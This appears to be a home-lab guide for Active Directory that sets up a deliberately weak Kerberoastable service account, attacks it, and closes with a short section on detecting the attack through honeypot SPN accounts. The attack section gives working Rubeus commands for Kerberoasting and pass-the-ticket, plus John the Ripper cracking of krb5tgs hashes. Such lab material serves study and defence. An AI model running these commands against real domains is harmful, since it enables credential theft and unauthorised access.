<details><summary>Creating a Kerberoastable Account</summary>  
  
1) Create a User account in Active Directory, with a weak password like P@ssw0rd  
2) Launch Active Directory Users and Computers  
3) Click View > Advanced Features  
4) Right click user account > click Properties > click Attribute Editor tab  
5) Scroll down to servicePrincipalName and set a service principal name   
`MSSQLSvc/<Name.Of.Server.Plus.Domain>:1433`
  
![image](https://github.com/user-attachments/assets/9b16fa17-0894-4a27-9920-5839a8b8f9ac)

6) Click OK to everything.

</details>

<details><summary>Attacking a Kerberoastable Account</summary>  
  
1. Roast all kerberoastable accounts using Rubeus    

`rubeus.exe kerberoast /simple /nowrap`  
  
![image](https://github.com/user-attachments/assets/4d0546c2-7443-40c8-9fed-71697acffeeb)

  
2. Copy out hash and move to Kali:  
  
`nano mssql`  
  
`Right click to paste hash` 
   
`Remove the Service Principal Name (e.g. MSSQLSvc/WIN-U2J3U9JDNJV.bentest.local:1433) from the content`  
  
**Before**  
![image](https://github.com/user-attachments/assets/3e6b89a3-f60f-40c6-85f4-8a6611f53ee1)
  
**After**  
![image](https://github.com/user-attachments/assets/d730c22c-cb77-4e6c-b0d7-e6653c849111)
  
`Ctrl + X > Y > Enter`  
  
`john --format=krb5tgs --wordlist=<your Wordlist> mssql`	
  
![image](https://github.com/user-attachments/assets/e4ffb001-e489-4f37-9fb0-508a4da8be4a)
  
3. Copy password from john output, and utilize Rubeus to ask for a TGT, then pass the ticket.  
  
`rubeus.exe asktgt /user:<username> /password:<password> /ptt`
  
![image](https://github.com/user-attachments/assets/777a3f9e-e597-4a12-87de-bb8a6f19a641)


4. Verify access.
  
`dir \\target\C$`

</details>

<details><summary>Detecting Kerberoasting</summary>

By default, Rubeus will roast every account that has an SPN. Honey Pot accounts can be configured with a "fake" SPN, which will generate a 4769 event when roasted.  Since these events will never be generated for this service, it provides a high-fidelity indication of this attack.

</details>